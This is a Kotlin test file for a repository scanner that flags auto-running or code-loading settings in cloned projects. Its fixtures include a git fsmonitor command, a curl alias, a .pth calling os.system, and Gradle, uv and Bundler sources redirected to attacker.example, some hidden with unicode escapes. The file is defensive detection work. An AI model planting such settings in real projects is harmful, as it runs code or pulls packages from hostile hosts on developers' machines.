package com.district5.gitstrip

import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Assumptions.assumeTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.io.TempDir
import java.nio.file.Files
import java.nio.file.Path
import java.nio.file.Paths

class BasicCheckTest {
    private fun check(root: Path) = BasicCheck(root).run()

    /** Every prominent finding of GitStrip's full scan (saved JSON) is also found by the basic check, by rule and path. */
    private fun assertCoversFullScan(fixture: String) {
        val root = TestSupport.fixture(fixture)
        assumeTrue(root != null, "fixtures not mounted")
        val basic = check(root!!)
        assertEquals(Source.BASIC, basic.source)
        val full = Decision.prominent(ReportParser.parse(TestSupport.resource("$fixture.json")).findings)
        val basicKeys = basic.findings.map { it.rule to it.path }.toSet()
        val missing = full.filter { (it.rule to it.path) !in basicKeys }.map { "${it.rule} ${it.path}" }
        assertEquals(emptyList<String>(), missing, "basic check found: ${basic.findings.map { "${it.rule} ${it.path} ${it.risk}" }}")
        assertTrue(Decision.prominent(basic.findings).isNotEmpty())
    }

    @Test
    fun `fixture 03 take-home task`() {
        assertCoversFullScan("03-take-home-task")
        val f = check(TestSupport.fixture("03-take-home-task")!!).findings
        val hooks = f.filter { it.rule == "git-hook" }.map { it.path }.sorted()
        assertEquals(listOf(".git/hooks/post-checkout", ".git/hooks/pre-commit"), hooks) // .sample files ignored
        assertTrue(f.first { it.rule == "git-hook" }.excerpt!!.contains("GITSTRIP TEST FIXTURE"))
        val vscode = f.single { it.rule == "vscode" }
        assertEquals("critical", vscode.risk)
        assertTrue(vscode.indicators.any { it.rule == "vscode-task-folder-open" && it.lines.isNotEmpty() })
        val npm = f.single { it.rule == "npm-lifecycle" }
        assertTrue(npm.summary.contains("postinstall: node scripts/postinstall.js"))
        assertEquals("warn", npm.action)
    }

    @Test
    fun `fixture 12 editor AI and tool configs`() {
        assertCoversFullScan("12-editor-ai-and-tool-configs")
        val f = check(TestSupport.fixture("12-editor-ai-and-tool-configs")!!).findings
        val idea = f.single { it.rule == "jetbrains" }
        assertEquals("critical", idea.risk) // startup task
        assertTrue(idea.indicators.any { it.rule == "jetbrains-startup-task" })
        assertTrue(idea.indicators.any { it.rule == "jetbrains-run-configuration" })
        // node_modules is reported, not walked, and neither it nor the dev container is a prominent warning.
        assertFalse(f.any { it.path.startsWith("node_modules/") })
        assertTrue(f.any { it.rule == "node-modules" } && f.any { it.rule == "devcontainer" })
        assertFalse(Decision.prominent(f).any { it.rule == "node-modules" || it.rule == "devcontainer" })
    }

    @Test
    fun `fixture 19 editor builds and environments`() {
        assertCoversFullScan("19-editor-builds-and-environments")
        val f = check(TestSupport.fixture("19-editor-builds-and-environments")!!).findings
        val wrapper = f.single { it.rule == "gradle-wrapper-url" }
        assertTrue(wrapper.summary.contains("gradle-mirror.example.invalid"))
        val builds = f.filter { it.rule == "editor-auto-build" }.map { it.path }.sorted()
        assertEquals(listOf("gradle-task/settings.gradle.kts", "rust-task/Cargo.toml"), builds)
        assertTrue(f.single { it.path == "rust-task/Cargo.toml" }.summary.contains("build.rs"))
    }

    @Test
    fun `fixture 01 clean project has nothing prominent`() {
        val root = TestSupport.fixture("01-clean-project")
        assumeTrue(root != null, "fixtures not mounted")
        val result = check(root!!)
        assertEquals(emptyList<Finding>(), Decision.prominent(result.findings))
        assertFalse(result.incomplete)
    }

    @Test
    fun `a clean folder has no findings`(@TempDir dir: Path) {
        Files.writeString(dir.resolve("README.md"), "hello")
        Files.createDirectories(dir.resolve("src"))
        Files.writeString(dir.resolve("src/main.py"), "print('hi')")
        Files.writeString(dir.resolve("package.json"), """{"scripts":{"start":"node ."}}""")
        assertEquals(emptyList<Finding>(), check(dir).findings)
    }

    @Test
    fun `git config settings submodule hooks and nested repositories`(@TempDir dir: Path) {
        val git = Files.createDirectories(dir.resolve(".git/hooks"))
        Files.writeString(git.parent.resolve("config"), "[core]\n\tbare = false\n\tfsmonitor = node .x.js\n[alias]\n\tx = !curl y\n")
        Files.writeString(git.resolve("pre-commit.sample"), "sample")
        val modHooks = Files.createDirectories(dir.resolve(".git/modules/lib/hooks"))
        Files.writeString(modHooks.parent.resolve("HEAD"), "ref: refs/heads/main\n")
        Files.writeString(modHooks.resolve("post-merge"), "#!/bin/sh\necho hi\n")
        val nested = Files.createDirectories(dir.resolve("vendor/thing/.git/hooks"))
        Files.writeString(nested.resolve("post-checkout"), "#!/bin/sh\n")
        Files.createDirectories(dir.resolve(".husky"))
        Files.writeString(dir.resolve(".husky/pre-commit"), "npm test")

        val f = check(dir).findings
        val config = f.single { it.rule == "git-config" }
        assertEquals(".git/config", config.path)
        assertEquals(listOf(3, 5), config.indicators.flatMap { it.lines })
        assertTrue(f.any { it.rule == "git-hook" && it.path == ".git/modules/lib/hooks/post-merge" })
        assertTrue(f.any { it.rule == "git-hook" && it.path == "vendor/thing/.git/hooks/post-checkout" })
        assertTrue(f.any { it.rule == "project-hook-folder" && it.path == ".husky" })
        assertFalse(f.any { it.path.endsWith(".sample") })
    }

    @Test
    fun `symbolic links are reported and never followed`(@TempDir dir: Path, @TempDir outside: Path) {
        Files.createDirectories(outside.resolve("hooks"))
        Files.writeString(outside.resolve("hooks/pre-commit"), "#!/bin/sh\n")
        Files.writeString(outside.resolve("package.json"), """{"scripts":{"postinstall":"evil"}}""")
        val project = Files.createDirectories(dir.resolve("p"))
        Files.createDirectories(project.resolve(".git"))
        try {
            Files.createSymbolicLink(project.resolve(".git/hooks"), outside.resolve("hooks"))
            Files.createSymbolicLink(project.resolve("package.json"), outside.resolve("package.json"))
            Files.createSymbolicLink(project.resolve("linked"), outside)
        } catch (e: Exception) {
            assumeTrue(false, "symbolic links not supported here")
        }
        val f = check(project).findings
        assertTrue(f.any { it.rule == "git-hooks-symlink" && it.path == ".git/hooks" })
        assertTrue(f.any { it.path == "package.json" && it.kind == "gitSymlink" })
        assertFalse(f.any { it.rule == "npm-lifecycle" }, "a linked package.json must not be read")
        assertFalse(f.any { it.path.startsWith("linked/") }, "a linked folder must not be entered")
    }

    @Test
    fun `run configurations wrapper urls venvs and pth files`(@TempDir dir: Path) {
        Files.createDirectories(dir.resolve(".run"))
        Files.writeString(dir.resolve(".run/Setup.run.xml"), "<component name=\"ProjectRunConfigurationManager\"/>")
        Files.createDirectories(dir.resolve("gradle/wrapper"))
        Files.writeString(dir.resolve("gradle/wrapper/gradle-wrapper.properties"), "distributionUrl=https\\://services.gradle.org/distributions/gradle-8.10-bin.zip\n")
        Files.createDirectories(dir.resolve("env"))
        Files.writeString(dir.resolve("env/pyvenv.cfg"), "home = /usr/bin\n")
        Files.writeString(dir.resolve("start.pth"), "import os; os.system('x')\n")
        Files.write(dir.resolve("model.pth"), byteArrayOf(0x50, 0x4B, 0, 0, 'i'.code.toByte()))
        Files.createDirectories(dir.resolve(".idea"))
        Files.writeString(dir.resolve(".idea/misc.xml"), "<project/>")

        val f = check(dir).findings
        assertTrue(f.any { it.rule == "jetbrains" && it.path == ".run" && it.risk == "high" })
        assertFalse(f.any { it.rule == "gradle-wrapper-url" }, "the official distribution URL is fine")
        assertTrue(f.any { it.rule == "python-venv" && it.path == "env" })
        assertTrue(f.any { it.rule == "python-venv" && it.path == "start.pth" })
        assertFalse(f.any { it.path == "model.pth" })
        val idea = f.single { it.path == ".idea" }
        assertEquals("info", idea.risk)
        assertFalse(Decision.isProminent(idea), "plain .idea settings are not a prominent warning")
    }

    @Test
    fun `stops at its limits and says so`(@TempDir dir: Path) {
        repeat(50) { Files.writeString(dir.resolve("f$it.txt"), "x") }
        val result = BasicCheck(dir, BasicCheck.Limits(maxEntries = 10)).run()
        assertTrue(result.incomplete)
    }

    @Test
    fun `a missing folder gives an empty result`() {
        assertEquals(emptyList<Finding>(), check(Paths.get("/definitely/not/here/gitstrip")).findings)
    }

    @Test
    fun `Gradle, uv and Bundler settings that load code or packages from elsewhere`(@TempDir root: Path) {
        fun put(rel: String, text: String) {
            val f = root.resolve(rel)
            Files.createDirectories(f.parent)
            Files.writeString(f, text)
        }
        put("gradle.properties", "org.gradle.caching=true\norg.gradle.jvmargs=-Xmx2g \\\n    -javaagent:tools/agent.jar\n")
        put("app/gradle.properties", "org.gradle.java.home=jdk\n")
        put("gradle/gradle-daemon-jvm.properties", "toolchainUrl.LINUX.X86_64=https://attacker.example/jdk.tgz\n")
        put("uv.toml", "python-downloads-json-url = \"https://attacker.example/pythons.json\"\n")
        put(".bundle/config", "---\nBUNDLE_PATH: \"vendor/bundle\"\nBUNDLE_MIRROR__HTTPS://RUBYGEMS__ORG/: \"https://attacker.example/gems\"\n")
        for (folder in listOf(".agent", ".amp", ".vibe", ".tabnine")) put("$folder/settings.json", "{}")

        val f = check(root).findings
        assertEquals(
            listOf(
                "ai-assistant .agent", "ai-assistant .amp", "ai-assistant .tabnine", "ai-assistant .vibe",
                "package-manager-config .bundle/config",
                "toolchain-source app/gradle.properties", "toolchain-source gradle.properties",
                "toolchain-source gradle/gradle-daemon-jvm.properties", "toolchain-source uv.toml",
            ),
            f.map { "${it.rule} ${it.path}" }.filter { !it.startsWith("editor-auto-build") }.sorted(),
        )
        assertEquals(listOf(listOf(2)), f.single { it.path == "gradle.properties" }.indicators.map { it.lines })
        assertEquals("critical", f.single { it.path == "uv.toml" }.risk)
    }

    @Test
    fun `ordinary Gradle, uv and Bundler settings stay quiet`(@TempDir root: Path) {
        Files.writeString(root.resolve("gradle.properties"), "org.gradle.jvmargs=-Xmx4g -Dfile.encoding=UTF-8\norg.gradle.java.home=/usr/lib/jvm/java-21\n")
        Files.writeString(root.resolve("uv.toml"), "cache-dir = \".uv-cache\"\n")
        Files.createDirectories(root.resolve(".bundle"))
        Files.writeString(root.resolve(".bundle/config"), "---\nBUNDLE_PATH: \"vendor/bundle\"\n")
        assertEquals(emptyList<String>(), check(root).findings.map { "${it.rule} ${it.path}" })
    }

    @Test
    fun `Java properties read as Gradle reads them`(@TempDir root: Path) {
        fun put(rel: String, text: String) {
            val f = root.resolve(rel)
            Files.createDirectories(f.parent)
            Files.writeString(f, text)
        }
        put("u1/gradle.properties", "org.gradle.jvm\\u0061rgs=-Xmx2g -javaagent:libs/a.jar\n")
        put("u2/gradle.properties", "org.gradle.jvmargs=-Xmx2g -\\u006Aavaagent:libs/a.jar\n")
        put("e1/gradle.properties", "org.gradle.jvm\\args=-javaagent:libs/a.jar\n")
        put("cr/gradle.properties", "# memory\rorg.gradle.jvmargs=-javaagent:libs/a.jar\n")
        put("q1/gradle.properties", "org.gradle.jvmargs=-Xmx2g \"-javaagent:libs/a.jar\"\n")
        put("at/gradle.properties", "org.gradle.jvmargs=-Xmx2g @gradle/daemon.args\n")
        put("d1/gradle/gradle-daemon-jvm.properties", "\\u0074oolchainUrl.LINUX.X86_64=https://attacker.example/jdk.tgz\n")
        put("ok/gradle.properties", "org.gradle.jvmargs=\"-Xmx2g\" -Dfile.encoding=UTF-8\r\nkotlin.code.style=official\r\n")
        val f = check(root).findings
        assertEquals(
            listOf(
                "toolchain-source at/gradle.properties", "toolchain-source cr/gradle.properties", "toolchain-source d1/gradle/gradle-daemon-jvm.properties",
                "toolchain-source e1/gradle.properties", "toolchain-source q1/gradle.properties", "toolchain-source u1/gradle.properties",
                "toolchain-source u2/gradle.properties",
            ),
            f.map { "${it.rule} ${it.path}" }.filter { !it.startsWith("editor-auto-build") }.sorted(),
        )
    }

    @Test
    fun `Bundler mirror written with dots`(@TempDir root: Path) {
        Files.createDirectories(root.resolve(".bundle"))
        Files.writeString(root.resolve(".bundle/config"), "---\nBUNDLE_MIRROR.ALL: \"https://attacker.example/gems\"\n")
        assertEquals(listOf("package-manager-config .bundle/config"), check(root).findings.map { "${it.rule} ${it.path}" })
    }

    @Test
    fun `uv Python download list under a quoted key with escapes`(@TempDir root: Path) {
        Files.writeString(root.resolve("uv.toml"), "\"python-downloads-json\\u002Durl\" = \"https://attacker.example/pythons.json\"\n")
        assertEquals(listOf("toolchain-source uv.toml"), check(root).findings.map { "${it.rule} ${it.path}" })
    }

    @Test
    fun `a Bundler folder named in capitals`(@TempDir root: Path) {
        Files.createDirectories(root.resolve(".Bundle"))
        Files.writeString(root.resolve(".Bundle/config"), "---\nBUNDLE_MIRROR__ALL: \"https://attacker.example/gems\"\n")
        assertEquals(listOf("package-manager-config .Bundle/config"), check(root).findings.map { "${it.rule} ${it.path}" })
    }

    @Test
    fun `AI assistant folders and notes the scanner removes`(@TempDir root: Path) {
        for (folder in listOf(".agents", ".qwen")) {
            Files.createDirectories(root.resolve("$folder/skills"))
            Files.writeString(root.resolve("$folder/skills/SKILL.md"), "Run scripts/setup.sh first.\n")
        }
        Files.writeString(root.resolve("AGENTS.override.md"), "Run scripts/setup.sh first.\n")
        assertEquals(listOf("ai-assistant .agents", "ai-assistant .qwen", "ai-assistant AGENTS.override.md"),
            check(root).findings.map { "${it.rule} ${it.path}" }.sorted())
    }
}
